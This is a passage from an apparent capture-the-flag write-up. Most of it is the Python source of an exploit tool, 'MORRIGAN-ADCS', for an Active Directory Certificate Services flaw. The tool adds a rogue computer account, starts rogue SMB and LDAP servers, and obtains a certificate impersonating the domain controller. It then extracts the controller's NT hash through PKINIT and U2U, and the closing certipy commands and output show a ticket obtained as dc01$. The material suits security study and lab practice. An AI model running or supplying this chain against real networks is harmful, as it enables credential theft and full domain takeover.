               ("nonce", core.Integer, {"tag_type":TAG,"tag":7}),
               ("etype", _SeqEnc, {"tag_type":TAG,"tag":8}),
               ("additional-tickets", _SeqTicket, {"tag_type":TAG,"tag":11,"optional":True})]

class _KdcReq(core.Sequence):
    _fields = [("pvno", core.Integer, {"tag_type":TAG,"tag":1}),
               ("msg-type", core.Integer, {"tag_type":TAG,"tag":2}),
               ("padata", _MethodData, {"tag_type":TAG,"tag":3,"optional":True}),
               ("req-body", _KdcReqBody, {"tag_type":TAG,"tag":4})]

class _AsReq(_KdcReq):
    explicit = (APPLICATION, 10)

class _PaPacReq(core.Sequence):
    _fields = [("include-pac", core.Boolean, {"tag_type":TAG,"tag":0})]

class _PKAuth(core.Sequence):
    _fields = [("cusec", core.Integer, {"tag_type":"explicit","tag":0}),
               ("ctime", core.GeneralizedTime, {"tag_type":"explicit","tag":1}),
               ("nonce", core.Integer, {"tag_type":"explicit","tag":2}),
               ("paChecksum", core.OctetString, {"tag_type":"explicit","tag":3,"optional":True})]

class _AuthPack(core.Sequence):
    _fields = [("pkAuthenticator", _PKAuth, {"tag_type":"explicit","tag":0}),
               ("clientPublicValue", asn1keys.PublicKeyInfo, {"tag_type":"explicit","tag":1,"optional":True}),
               ("clientDHNonce", core.OctetString, {"tag_type":"explicit","tag":3,"optional":True})]

class _PaPkAsReq(core.Sequence):
    _fields = [("signedAuthPack", core.OctetString, {"tag_type":"implicit","tag":0})]

class _DHRepInfo(core.Sequence):
    _fields = [("dhSignedData", core.OctetString, {"tag_type":"implicit","tag":0}),
               ("serverDHNonce", core.OctetString, {"tag_type":"explicit","tag":1,"optional":True})]

class _PaPkAsRep(core.Choice):
    _alternatives = [("dhInfo", _DHRepInfo, {"explicit":(2,0)}),
                     ("encKeyPack", core.OctetString, {"implicit":(2,1)})]

class _KDCDHKeyInfo(core.Sequence):
    _fields = [("subjectPublicKey", core.BitString, {"tag_type":"explicit","tag":0}),
               ("nonce", core.Integer, {"tag_type":"explicit","tag":1})]


PKINIT_OID = "1.3.6.1.5.2.3.1"
CMS_SD_OID = "1.2.840.113549.1.7.2"
DH_KA_OID = "1.2.840.10046.2.1"

class DirtyDH:
    def __init__(self):
        self.p, self.g = DH_P, DH_G
        self.priv = os.urandom(32); self.priv_int = int.from_bytes(self.priv, "big")
        self.nonce = os.urandom(32)
    def pub(self): return pow(self.g, self.priv_int, self.p)
    def exchange(self, peer):
        sk = pow(peer, self.priv_int, self.p); h = hex(sk)[2:]
        if len(h) % 2: h = "0" + h
        return bytes.fromhex(h)

def sign_authpack(data, key, cert_der):
    cert_a = asn1x509.Certificate.load(cert_der)
    da = {"algorithm": asn1algos.DigestAlgorithmId("sha1")}
    si = {"version":"v1",
          "sid": asn1cms.IssuerAndSerialNumber({"issuer":cert_a.issuer,"serial_number":cert_a.serial_number}),
          "digest_algorithm": asn1algos.DigestAlgorithm(da),
          "signed_attrs": [asn1cms.CMSAttribute({"type":"content_type","values":[PKINIT_OID]}),
                           asn1cms.CMSAttribute({"type":"message_digest","values":[hdigest(data, hashes.SHA1)]})],
          "signature_algorithm": asn1algos.SignedDigestAlgorithm({"algorithm":"sha1_rsa"}),
          "signature": b""}
    si["signature"] = key.sign(asn1cms.CMSAttributes(si["signed_attrs"]).dump(),
                               padding.PKCS1v15(), hashes.SHA1())
    sd = {"version":"v3", "digest_algorithms":[asn1algos.DigestAlgorithm(da)],
          "encap_content_info": asn1cms.EncapsulatedContentInfo({"content_type":PKINIT_OID,"content":data}),
          "certificates":[cert_a],
          "signer_infos": asn1cms.SignerInfos([asn1cms.SignerInfo(si)])}
    return asn1cms.ContentInfo({"content_type":CMS_SD_OID,"content":asn1cms.SignedData(sd)}).dump()

def build_pkinit_asreq(username, domain, key, cert_der):
    now = datetime.now(timezone.utc)
    body = {"kdc-options": _KDCOpts({"forwardable","renewable","renewable-ok"}),
            "cname": _PrincipalName({"name-type":_NameType.PRINCIPAL,"name-string":[username]}),
            "realm": domain.upper(),
            "sname": _PrincipalName({"name-type":_NameType.SRV_INST,"name-string":["krbtgt",domain.upper()]}),
            "till": (now + timedelta(days=1)).replace(microsecond=0),
            "rtime": (now + timedelta(days=1)).replace(microsecond=0),
            "nonce": getrandbits(31), "etype":[_EncType.AES256, _EncType.AES128]}
    kb = _KdcReqBody(body); cksum = hdigest(kb.dump(), hashes.SHA1)
    auth = {"cusec":now.microsecond,"ctime":now.replace(microsecond=0),"nonce":getrandbits(31),"paChecksum":cksum}
    dh = DirtyDH()
    dhp = {"p":dh.p,"g":dh.g,"q":0}
    pka = {"algorithm":asn1keys.PublicKeyAlgorithm({"algorithm":DH_KA_OID,
            "parameters":asn1keys.DomainParameters(dhp)}),"public_key":dh.pub()}
    ap = _AuthPack({"pkAuthenticator":_PKAuth(auth),
                    "clientPublicValue":asn1keys.PublicKeyInfo(pka),"clientDHNonce":dh.nonce})
    signed = sign_authpack(ap.dump(), key, cert_der)
    pa_pk = _PaPkAsReq(); pa_pk["signedAuthPack"] = signed
    pa_pac = {"padata-type":e2i(constants.PreAuthenticationDataTypes.PA_PAC_REQUEST),
              "padata-value":_PaPacReq({"include-pac":True}).dump()}
    pa_pki = {"padata-type":e2i(constants.PreAuthenticationDataTypes.PA_PK_AS_REQ),
              "padata-value":pa_pk.dump()}
    asreq = {"pvno":5,"msg-type":10,"padata":[pa_pac,pa_pki],"req-body":kb}
    return _AsReq(asreq).dump(), dh


def pkinit_and_hash(pfx_data, username, domain, dc_ip):
    key, cert, _ = pkcs12.load_key_and_certificates(pfx_data, None)
    cert_der = cert.public_bytes(Encoding.DER)
    as_req, dh = build_pkinit_asreq(username, domain, key, cert_der)
    tgt = sendReceive(as_req, domain, dc_ip)
    as_rep = decoder.decode(tgt, asn1Spec=AS_REP())[0]
    for pa in as_rep["padata"]:
        if pa["padata-type"] == 17:
            pk_rep = _PaPkAsRep.load(bytes(pa["padata-value"])).native; break
    else:
        raise RuntimeError("PA_PK_AS_REP not in AS_REP")
    ci = asn1cms.ContentInfo.load(pk_rep["dhSignedData"]).native
    ki = ci["content"]["encap_content_info"]
    ad = _KDCDHKeyInfo.load(ki["content"]).native
    pub = int.from_bytes(core.BitString(ad["subjectPublicKey"]).dump()[7:], "big", signed=False)
    shared = dh.exchange(pub); sn = pk_rep["serverDHNonce"]
    full = shared + dh.nonce + sn
    etype = as_rep["enc-part"]["etype"]; cipher = _enctype_table[etype]
    t_key = truncate_key(full, 32 if etype == _EncType.AES256 else 16)
    k = Key(cipher.enctype, t_key)
    dec = cipher.decrypt(k, 3, as_rep["enc-part"]["cipher"])
    enc_part = decoder.decode(dec, asn1Spec=EncASRepPart())[0]
    ci2 = _enctype_table[int(enc_part["key"]["keytype"])]
    sess_key = Key(ci2.enctype, bytes(enc_part["key"]["keyvalue"]))
    ccache = CCache(); ccache.fromTGT(tgt, k, None)
    ccname = f"{username.rstrip('$')}.ccache"
    Path(ccname).write_bytes(ccache.getData())
    # U2U to extract NT hash
    ap_req = AP_REQ(); ap_req["pvno"] = 5; ap_req["msg-type"] = e2i(constants.ApplicationTagNumbers.AP_REQ)
    ap_req["ap-options"] = constants.encodeFlags([])
    ticket = Ticket(); ticket = ticket.from_asn1(as_rep["ticket"])
    seq_set(ap_req, "ticket", ticket.to_asn1)
    authenticator = Authenticator(); authenticator["authenticator-vno"] = 5
    authenticator["crealm"] = bytes(as_rep["crealm"])
    cn = Principal(); cn = cn.from_asn1(as_rep, "crealm", "cname")
    seq_set(authenticator, "cname", cn.components_to_asn1)
    now = datetime.now(timezone.utc)
    authenticator["cusec"] = now.microsecond; authenticator["ctime"] = KerberosTime.to_asn1(now)
    enc_auth = cipher.encrypt(sess_key, 7, encoder.encode(authenticator), None)
    ap_req["authenticator"] = noValue; ap_req["authenticator"]["etype"] = cipher.enctype
    ap_req["authenticator"]["cipher"] = enc_auth
    tgs = TGS_REQ(); tgs["pvno"] = 5; tgs["msg-type"] = e2i(constants.ApplicationTagNumbers.TGS_REQ)
    tgs["padata"] = noValue; tgs["padata"][0] = noValue
    tgs["padata"][0]["padata-type"] = e2i(constants.PreAuthenticationDataTypes.PA_TGS_REQ)
    tgs["padata"][0]["padata-value"] = encoder.encode(ap_req)
    rb = seq_set(tgs, "req-body")
    opts = [e2i(constants.KDCOptions.forwardable), e2i(constants.KDCOptions.renewable),
            e2i(constants.KDCOptions.canonicalize), e2i(constants.KDCOptions.enc_tkt_in_skey),
            e2i(constants.KDCOptions.renewable_ok)]
    rb["kdc-options"] = constants.encodeFlags(opts)
    sn = Principal(username, type=e2i(constants.PrincipalNameType.NT_UNKNOWN))
    seq_set(rb, "sname", sn.components_to_asn1)
    rb["realm"] = str(as_rep["crealm"])
    rb["till"] = KerberosTime.to_asn1(datetime.now(timezone.utc) + timedelta(days=1))
    rb["nonce"] = getrandbits(31)
    seq_set_iter(rb, "etype", (int(cipher.enctype), e2i(constants.EncryptionTypes.rc4_hmac)))
    seq_set_iter(rb, "additional-tickets", (ticket.to_asn1(TicketAsn1()),))
    tgs_resp = sendReceive(encoder.encode(tgs), domain, dc_ip)
    tgs_rep = decoder.decode(tgs_resp, asn1Spec=TGS_REP())[0]
    ct = tgs_rep["ticket"]["enc-part"]["cipher"]
    nc = _enctype_table[int(tgs_rep["ticket"]["enc-part"]["etype"])]
    pt = nc.decrypt(sess_key, 2, ct)
    etp = decoder.decode(pt, asn1Spec=EncTicketPart())[0]
    ad_rel = decoder.decode(etp["authorization-data"][0]["ad-data"], asn1Spec=AD_IF_RELEVANT())[0]
    pac = PACTYPE(ad_rel[0]["ad-data"].asOctets()); buf = pac["Buffers"]
    sp_key = Key(18, t_key)
    nt_h = lm_h = None
    for _ in range(pac["cBuffers"]):
        ib = PAC_INFO_BUFFER(buf); data = pac["Buffers"][ib["Offset"]-8:][:ib["cbBufferSize"]]
        if ib["ulType"] == 2:
            ci3 = PAC_CREDENTIAL_INFO(data); nc2 = _enctype_table[ci3["EncryptionType"]]
            out = nc2.decrypt(sp_key, 16, ci3["SerializedData"])
            ts = TypeSerialization1(out); nd = out[len(ts)+4:]
            pcc = PAC_CREDENTIAL_DATA(nd)
            for cred in pcc["Credentials"]:
                cs2 = NTLM_SUPPLEMENTAL_CREDENTIAL(b"".join(cred["Credentials"]))
                lm_h = cs2["LmPassword"].hex() if any(cs2["LmPassword"]) else "aad3b435b51404eeaad3b435b51404ee"
                nt_h = cs2["NtPassword"].hex(); break
            break
        buf = buf[len(ib):]
    return nt_h, lm_h, ccname


MSRPC_UUID_ICPR = uuidtup_to_bin(("91ae6020-9e3c-11cf-8d7c-00aa00c091be", "0.0"))

class CERTTRANSBLOB(NDRSTRUCT):
    structure = (("cb", ULONG), ("pb", PBYTE))

class CertServerRequest(NDRCALL):
    opnum = 0
    structure = (("dwFlags", DWORD), ("pwszAuthority", LPWSTR), ("pdwRequestId", DWORD),
                 ("pctbAttribs", CERTTRANSBLOB), ("pctbRequest", CERTTRANSBLOB))

class CertServerRequestResponse(NDRCALL):
    structure = (("pdwRequestId", DWORD), ("pdwDisposition", ULONG),
                 ("pctbCert", CERTTRANSBLOB), ("pctbEncodedCert", CERTTRANSBLOB),
                 ("pctbDispositionMessage", CERTTRANSBLOB))

def request_cert(ca_ip, ca_name, domain, comp_name, comp_hash, dc_ip,
                 attacker_ip, rmd_value, template="Machine"):
    _debug(f"CA request: authority={ca_name!r}, endpoint={ca_ip}, template={template!r}, "
           f"cdc={attacker_ip}, rmd={rmd_value!r}")
    key = rsa_mod.generate_private_key(65537, 2048)
    hostname = f"{comp_name.rstrip('$')}.{domain}"
    # The request SAN identity is the impersonated target DC's DNS name
    # (rmd_value), not the rogue computer's.  On a CA that honors request SANs
    # (EDITF_ATTRIBUTESUBJECTALTNAME2 / ESC6) the CA stamps this value into the
    # issued cert's dNSName SAN; keeping the rogue name there makes PKINIT as the
    # target account fail with KDC_ERR_CLIENT_NAME_MISMATCH.  On build-from-AD
    # templates the request SAN is ignored and the SAN is built from the chased
    # directory data, so this is a safe no-op.  Credit: issue #1 commenter.
    csr = (x509.CertificateSigningRequestBuilder()
           .subject_name(x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, hostname)]))
           .add_extension(x509.SubjectAlternativeName([x509.DNSName(rmd_value)]), critical=False)
           .sign(key, hashes.SHA256()))
    csr_der = csr.public_bytes(Encoding.DER)
    attrs = [f"CertificateTemplate:{template}", f"SAN:dns={rmd_value}",
             f"cdc:{attacker_ip}", f"rmd:{rmd_value}"]
    attr_bytes = checkNullString("\n".join(attrs)).encode("utf-16le")
    pctb_attribs = CERTTRANSBLOB(); pctb_attribs["cb"] = len(attr_bytes); pctb_attribs["pb"] = attr_bytes
    pctb_request = CERTTRANSBLOB(); pctb_request["cb"] = len(csr_der); pctb_request["pb"] = csr_der
    req = CertServerRequest(); req["dwFlags"] = 0
    req["pwszAuthority"] = checkNullString(ca_name)
    req["pdwRequestId"] = 0; req["pctbAttribs"] = pctb_attribs; req["pctbRequest"] = pctb_request
    nt = comp_hash; dce = None
    try:
        binding = f"ncacn_np:{ca_ip}[\\pipe\\cert]"
        _debug(f"CA RPC attempt 1: {binding}")
        rpctransport = transport.DCERPCTransportFactory(binding)
        rpctransport.setRemoteHost(ca_ip)
        rpctransport.set_credentials(comp_name, "", domain, "", nt)
        rpctransport.set_kerberos(False, kdcHost=dc_ip)
        dce = rpctransport.get_dce_rpc()
        dce.set_auth_level(RPC_C_AUTHN_LEVEL_PKT_PRIVACY)
        dce.connect(); dce.bind(MSRPC_UUID_ICPR)
        _debug("CA RPC attempt 1: connected and bound to ICPR")
    except Exception as exc:
        _debug_exception("CA RPC attempt 1", exc)
        dce = None
    if dce is None:
        try:
            ep = epm.hept_map(ca_ip, MSRPC_UUID_ICPR, protocol="ncacn_ip_tcp")
            _debug(f"CA RPC attempt 2: endpoint mapper returned {ep}")
            rpctransport = transport.DCERPCTransportFactory(ep)
            rpctransport.setRemoteHost(ca_ip)
            rpctransport.set_credentials(comp_name, "", domain, "", nt)
            rpctransport.set_kerberos(False, kdcHost=dc_ip)
            dce = rpctransport.get_dce_rpc()
            dce.set_auth_level(RPC_C_AUTHN_LEVEL_PKT_PRIVACY)
            dce.connect(); dce.bind(MSRPC_UUID_ICPR)
            _debug("CA RPC attempt 2: connected and bound to ICPR")
        except Exception as e:
            _debug_exception("CA RPC attempt 2", e)
            raise RuntimeError(f"Cannot connect to CA RPC: {e}")
    _debug("CA RPC: submitting CertServerRequest")
    resp = dce.request(req, checkError=False)
    disp = resp["pdwDisposition"]
    request_id = resp["pdwRequestId"]
    _debug(f"CA RPC: request_id={request_id}, disposition={_cert_disposition(disp)}")
    if disp != 3:
        msg = b"".join(resp["pctbDispositionMessage"]["pb"]).decode("utf-16le", errors="replace")
        if (int(disp) & 0xFFFFFFFF) == 0x800706BA:
            _debug("CA RPC: in the observed cdc chase, 0x800706ba was a wrapper for a "
                   "CA-side callback failure; inspect the rogue SMB/LDAP and Netlogon "
                   "diagnostics for the underlying protocol error")
        raise RuntimeError(f"Cert request denied (0x{disp & 0xFFFFFFFF:08x}): {msg}")
    cert_der = b"".join(resp["pctbEncodedCert"]["pb"])
    cert = x509.load_der_x509_certificate(cert_der)
    pfx = pkcs12.serialize_key_and_certificates(b"", key, cert, None, NoEncryption())
    return pfx


def create_computer_ldaps(conn, dn, comp_name, comp_pass):
    comp_dn = f"CN={comp_name.rstrip('$')},CN=Computers,{dn}"
    attrs = {"sAMAccountName": comp_name,
             "userAccountControl": "4096",
             "unicodePwd": f'"{comp_pass}"'.encode("utf-16-le")}
    conn.add(comp_dn, ["top", "person", "organizationalPerson", "user", "computer"], attrs)

def create_computer_samr(dc_ip, domain, username, password, lmhash, nthash, comp_name, comp_pass):
    binding = epm.hept_map(dc_ip, samr.MSRPC_UUID_SAMR, protocol='ncacn_np')
    rpctransport = transport.DCERPCTransportFactory(binding)
    rpctransport.setRemoteHost(dc_ip)
    rpctransport.set_credentials(username, password, domain, lmhash, nthash)
    dce = rpctransport.get_dce_rpc(); dce.connect(); dce.bind(samr.MSRPC_UUID_SAMR)
    r = samr.hSamrConnect5(dce, '\\\\%s\x00' % dc_ip,
        samr.SAM_SERVER_ENUMERATE_DOMAINS | samr.SAM_SERVER_LOOKUP_DOMAIN)
    servHandle = r['ServerHandle']
    domains = samr.hSamrEnumerateDomainsInSamServer(dce, servHandle)['Buffer']['Buffer']
    nb_target = dns2nb(domain)
    try: sel = next(d['Name'] for d in domains if d['Name'].lower() == nb_target.lower())
    except StopIteration: sel = [d for d in domains if d['Name'].lower() != 'builtin'][0]['Name']
    domSID = samr.hSamrLookupDomainInSamServer(dce, servHandle, sel)['DomainId']
    domHandle = samr.hSamrOpenDomain(dce, servHandle,
        samr.DOMAIN_LOOKUP | samr.DOMAIN_CREATE_USER, domSID)['DomainHandle']
    try:
        samr.hSamrLookupNamesInDomain(dce, domHandle, [comp_name])
        raise RuntimeError(f"{comp_name} already exists")
    except samr.DCERPCSessionError as e:
        if e.error_code != 0xc0000073: raise
    r = samr.hSamrCreateUser2InDomain(dce, domHandle, comp_name,
        samr.USER_WORKSTATION_TRUST_ACCOUNT, samr.USER_FORCE_PASSWORD_CHANGE)
    userHandle = r['UserHandle']
    samr.hSamrSetPasswordInternal4New(dce, userHandle, comp_pass)
    openUser = samr.hSamrOpenUser(dce, domHandle, samr.MAXIMUM_ALLOWED,
        samr.hSamrLookupNamesInDomain(dce, domHandle, [comp_name])['RelativeIds']['Element'][0])
    req = samr.SAMPR_USER_INFO_BUFFER()
    req['tag'] = samr.USER_INFORMATION_CLASS.UserControlInformation
    req['Control']['UserAccountControl'] = samr.USER_WORKSTATION_TRUST_ACCOUNT
    samr.hSamrSetInformationUser2(dce, openUser['UserHandle'], req)
    samr.hSamrCloseHandle(dce, openUser['UserHandle'])
    samr.hSamrCloseHandle(dce, domHandle)
    samr.hSamrCloseHandle(dce, servHandle)
    dce.disconnect()

def create_computer(conn, dc_ip, domain, username, password, lmhash, nthash, comp_name, comp_pass, dn):
    try:
        _debug(f"Computer creation: trying LDAPS for {comp_name}")
        create_computer_ldaps(conn, dn, comp_name, comp_pass)
        _debug("Computer creation: LDAPS succeeded")
    except Exception as exc:
        _debug_exception("Computer creation via LDAPS", exc)
        _debug("Computer creation: falling back to SAMR")
        create_computer_samr(dc_ip, domain, username, password, lmhash, nthash, comp_name, comp_pass)
        _debug("Computer creation: SAMR succeeded")


def port_ok(h, p, t=1.0):
    try: s = socket.create_connection((h, p), t); s.close(); return True
    except Exception as exc:
        _debug_exception(f"Rogue server readiness check {h}:{p}", exc)
        return False

def main():
    global DEBUG
    print(BANNER)
    p = argparse.ArgumentParser(description="MORRIGAN-ADCS single-file CVE-2026-54121 validation engine",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""examples:
  sudo %(prog)s --check -d darkness.htb -u operator --dc-ip 10.10.10.10
  sudo %(prog)s -d darkness.htb -u operator --dc-ip 10.10.10.10 --dry-run
  sudo %(prog)s -d darkness.htb -u operator --dc-ip 10.10.10.10 --yes""")
    p.add_argument("--version", action="version", version=VERSION)
    p.add_argument("--about", action="store_true", help="show scope and research attribution")
    p.add_argument("--check", action="store_true", help="run dependency, network, privilege and port diagnostics")
    p.add_argument("--dry-run", action="store_true", help="discover and validate without starting rogue services or requesting a certificate")
    p.add_argument("--yes", action="store_true", help="skip the explicit AUTHORIZED confirmation")
    p.add_argument("--force", action="store_true", help="continue despite failed preflight checks")
    p.add_argument("--json-out", type=Path, help="write a sanitized JSON evidence summary")
    p.add_argument("--output-dir", type=Path, default=Path("morrigan-evidence"), help="private artifact directory")
    p.add_argument("--show-secrets", action="store_true", help="display recovered hash material (disabled by default)")
    p.add_argument("-d", "--domain", required=True, help="Domain DNS name")
    p.add_argument("-u", "--username", required=True, help="Low-priv domain user")
    auth = p.add_mutually_exclusive_group()
    auth.add_argument("-p", "--password", help="user password; omit for a hidden prompt")
    auth.add_argument("-H", "--hashes", help="NTLM hash (LM:NT or :NT)", metavar="[LM:]NT")
    p.add_argument("--dc-ip", required=True, help="Domain Controller IP")
    p.add_argument("--ca-ip", help="CA IP (optional)")
    p.add_argument("--ca", help="CA name (optional)")
    p.add_argument("--listener", help="Attacker IP for rogue servers (default: auto-detected)", metavar="IP")
    p.add_argument("--target-san", help="Computer account to impersonate, e.g. DC01$ or CA01$ (default: auto-discovered DC)", metavar="ACCOUNT$")
    p.add_argument("--template", default="Machine", help="Certificate template (default: Machine). Only templates with DNS name flags (nameFlag & 0x58000000) trigger the cdc chase")
    p.add_argument("--computer-name", help="Existing computer name (skip creation)")
    cred = p.add_mutually_exclusive_group()
    cred.add_argument("--computer-pass", help="Existing computer password")
    cred.add_argument("--computer-hash", help="Existing computer NT hash")
    p.add_argument("--use-ldap", action="store_true", help="Use LDAP (389) instead of LDAPS (636)")
    p.add_argument("--debug", action="store_true",
                   help="Show protocol stages, decoded errors and full tracebacks")
    args = p.parse_args()
    DEBUG = args.debug

    if args.about:
        print("Protocol research and initial public technique: @h0j3n and @aniqfakhrul.")
        print("AraizCorp additions: monolithic workflow, preflight, guarded execution, private artifacts and sanitized evidence.")
        return 0

    report = preflight_report(args.dc_ip, args.ca_ip, args.listener)
    print_preflight(report)
    if args.json_out:
        args.json_out.parent.mkdir(parents=True, exist_ok=True)
        args.json_out.write_text(json.dumps({"tool": "MORRIGAN-ADCS", "version": VERSION,
            "mode": "check" if args.check else "run", "domain": args.domain,
            "dc_ip": args.dc_ip, "preflight": report}, indent=2) + "\n", encoding="utf-8")
    if args.check:
        print("\nPreflight is an environment check, not proof that the target is vulnerable.")
        return 0 if report["ready"] else 1
    if not report["ready"] and not args.force:
        print("[-] Preflight failed; fix the diagnostics or use --force in an authorized lab.")
        return 2
    if not args.yes and not args.dry_run:
        answer = input("\nRun the CDC redirect chain in this authorized lab? [y/N]: ").strip().lower()
        if answer not in {"y", "yes"}:
            print("[!] Cancelled")
            return 2

    if os.geteuid() != 0:
        print("[!] Must run as root (ports 445+389)"); sys.exit(1)

    domain, user, dc_ip = args.domain, args.username, args.dc_ip
    password = args.password or ("" if args.hashes else getpass.getpass(f"Password for {domain}\\{user}: "))
    lmhash = nthash = ""
    if args.hashes:
        parts = args.hashes.split(":")
        lmhash = parts[0] if len(parts) > 1 else ""
        nthash = parts[-1]
    ca_ip = args.ca_ip
    nb = dns2nb(domain); dn = dns2dn(domain)

    log_level = logging.INFO if DEBUG else logging.CRITICAL
    logging.basicConfig(level=log_level, format="%(message)s", force=True)
    logging.getLogger("impacket").setLevel(log_level)
    # smbserver logs captured NetNTLM challenge-responses at INFO.
    logging.getLogger("impacket.smbserver").setLevel(
        logging.WARNING if DEBUG else logging.CRITICAL)
    logging.getLogger("impacket.dcerpc").setLevel(
        logging.DEBUG if DEBUG else logging.CRITICAL)
    for ln in ["rogue_lsa", "rogue_ldap"]:
        logging.getLogger(ln).setLevel(logging.DEBUG if DEBUG else logging.CRITICAL)
    _debug("Debug diagnostics enabled; credentials and cryptographic key material are not logged")

    print(f"[*] Connecting to {'LDAP' if args.use_ldap else 'LDAPS'}")
    conn = ldap_connect(dc_ip, domain, user, password, lmhash, nthash, dn, args.use_ldap)
    if not conn: print("[!] Cannot connect to LDAP"); sys.exit(1)

    print("[*] Detecting infrastructure")
    atk_ip = args.listener or detect_ip(dc_ip)
    if not atk_ip: print("[!] Cannot detect attacker IP (use --listener)"); sys.exit(1)

    ca_name = args.ca
    if not ca_name:
        e = ldap_query_one(conn, f"CN=Enrollment Services,CN=Public Key Services,CN=Services,CN=Configuration,{dn}",
                           "(objectClass=pKIEnrollmentService)", ["cn", "dNSHostName"])
        if e:
            ca_name = str(e.get("cn", ""))
            if not ca_ip and e.get("dNSHostName"):
                ca_ip = dns_resolve(str(e["dNSHostName"]), dc_ip)
    if not ca_name: print("[!] Cannot detect CA name (use --ca)"); sys.exit(1)
    if not ca_ip: ca_ip = dc_ip

    target_name = args.target_san
    if not target_name:
        e = ldap_query_one(conn, dn,
            "(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=8192))",
            ["sAMAccountName"])
        if e: target_name = str(e["sAMAccountName"])
        if not target_name: print("[!] Cannot discover DC (use --target-san)"); sys.exit(1)
    if not target_name.endswith("$"):
        target_name += "$"

    e = ldap_query_one(conn, dn, f"(&(objectCategory=computer)(sAMAccountName={target_name}))",
                       ["dNSHostName", "objectSid", "sAMAccountName"])
    if not e: print(f"[!] Cannot find '{target_name}' in AD"); sys.exit(1)
    target_name = str(e["sAMAccountName"])
    target_dns = str(e["dNSHostName"]) if e.get("dNSHostName") else f"{target_name.rstrip('$')}.{domain}"
    raw_sid = e["objectSid"]
    target_sid_bin = raw_sid if isinstance(raw_sid, bytes) else raw_sid.encode()
    target_sid = bin2sid(target_sid_bin)

    de = ldap_query(conn, dn, "(objectClass=*)", ["objectSid", "objectGUID"], Scope('baseObject'))
    de = de[0] if de else None
    if de:
        ds = de["objectSid"]
        domain_sid = bin2sid(ds if isinstance(ds, bytes) else ds.encode())
        dg = de.get("objectGUID")
        dguid = (dg if isinstance(dg, bytes) else dg.encode()).hex() if dg else "00" * 16
    else:
        domain_sid = "-".join(target_sid.split("-")[:-1]); dguid = "00" * 16

    print(f"    DC: {dc_ip} | CA: {ca_name} ({ca_ip})")
    print(f"    Target: {target_name} | SID: {target_sid}")

    if args.dry_run:
        print("[+] Discovery completed. Rogue services, account creation and certificate enrollment were not started.")
        return 0

    if args.computer_name and (args.computer_hash or args.computer_pass):
        comp_name = args.computer_name
        if not comp_name.endswith("$"): comp_name += "$"
        comp_pass = args.computer_pass or ""
        comp_hash = args.computer_hash or compute_nthash(comp_pass)
        print(f"[*] Using existing computer: {comp_name}")
    else:
        rnd = "".join(random.choices(string.ascii_uppercase, k=8))
        comp_name = f"GHOST{rnd}$"
        comp_pass = "CG" + secrets.token_hex(10) + "Aa1"
        print(f"[*] Creating computer: {comp_name}")
        try:
            create_computer(conn, dc_ip, domain, user, password, lmhash, nthash, comp_name, comp_pass, dn)
        except Exception as e:
            print(f"[!] Computer creation failed: {e}"); sys.exit(1)
        comp_hash = compute_nthash(comp_pass)

    try:
        print("[*] Starting rogue servers (LSA:445 + LDAP:389)")
        guid_le = bytes.fromhex(dguid) if dguid else b"\x00" * 16
        threading.Thread(target=_thread_entry, daemon=True,
            args=("Rogue LSA/SMB server", run_lsa, "0.0.0.0", 445, nb, domain, domain,
                  guid_le, domain_sid, comp_name, comp_hash, comp_pass, domain, dc_ip)).start()

        ldap_srv = RogueLDAP(domain, nb, comp_name, comp_hash, domain, dc_ip,
                              target_sid_bin, target_dns, target_name.rstrip("$"), target_name)
        threading.Thread(target=_thread_entry, daemon=True,
            args=("Rogue LDAP server", ldap_srv.serve, "0.0.0.0", 389)).start()

        for _ in range(15):
            time.sleep(1)
            if port_ok("127.0.0.1", 445) and port_ok("127.0.0.1", 389): break
        else:
            print("[!] Rogue servers failed to start"); sys.exit(1)

        print(f"[*] Requesting certificate (template={args.template}, cdc={atk_ip})")
        pfx_data = request_cert(ca_ip, ca_name, domain, comp_name, comp_hash,
                                dc_ip, atk_ip, target_dns, args.template)
        args.output_dir.mkdir(parents=True, exist_ok=True)
        try:
            os.chmod(args.output_dir, 0o700)
        except OSError:
            pass
        pfx_name = args.output_dir / f"{target_name.rstrip('$').lower()}.pfx"
        pfx_name.write_bytes(pfx_data)
        try:
            os.chmod(pfx_name, 0o600)
        except OSError:
            pass
        print(f"    Saved: {pfx_name}")

        print(f"[*] PKINIT as {target_name}")
        nt_h, lm_h, ccname = pkinit_and_hash(pfx_data, target_name.lower(), domain, dc_ip)

        if nt_h:
            print(f"[*] Credential material recovered for {target_name}")
            if args.show_secrets:
                print(f"    {target_name}:{lm_h}:{nt_h}")
            else:
                print("    [REDACTED — use --show-secrets only in a private terminal]")
            print(f"    ccache: {ccname}")
        else:
            print(f"[!] Could not extract NT hash from PAC")

        if args.json_out:
            evidence = json.loads(args.json_out.read_text(encoding="utf-8")) if args.json_out.exists() else {}
            evidence.update({"success": bool(nt_h), "target": target_name,
                             "pfx": str(pfx_name), "credential_material": "recovered" if nt_h else "not recovered"})
            args.json_out.write_text(json.dumps(evidence, indent=2) + "\n", encoding="utf-8")
        print("[*] MORRIGAN chain completed")
        return 0 if nt_h else 3
    except Exception as e:
        _debug_exception("Top-level exploit chain", e)
        print(f"[!] Failed: {e}")
        return 1

if __name__ == "__main__":
    signal.signal(signal.SIGINT, lambda *_: sys.exit(1))
    main()
```

</details>

### Clock skew and PKINIT as DC01$

In my run, the tool's final PKINIT step failed with `KRB_AP_ERR_SKEW`. The certificate had already been issued and saved, so the only problem was the time. `systemd-timesyncd` on my machine kept pulling the clock back after I set it.

If `ntpdate` works cleanly on your machine, the PKINIT step inside the tool should complete. For my run, I pulled the current time from LDAP and wrapped `certipy auth` with `faketime`, forcing `TZ=UTC` so the timestamp was not interpreted in my local timezone.

```bash
DC_STR=$(ldapsearch -x -H ldap://10.129.7.18 -s base -b '' currentTime \
  | awk '/currentTime:/ {print $2}' \
  | sed -E 's/^([0-9]{4})([0-9]{2})([0-9]{2})([0-9]{2})([0-9]{2})([0-9]{2}).*/\1-\2-\3 \4:\5:\6/')

TZ=UTC faketime -f "$DC_STR" certipy auth \
  -pfx morrigan-evidence/dc01.pfx \
  -dc-ip 10.129.7.18 -domain darkness.htb
```

```text
[*] Certificate identities:
[*]     SAN DNS Host Name: 'DC01.DARKNESS.HTB'
[*]     Security Extension SID: 'S-1-5-21-1152179935-589108180-1989892463-1000'
[*] Using principal: 'dc01$@darkness.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'dc01.ccache'
[*] Trying to retrieve NT hash for 'dc01$'
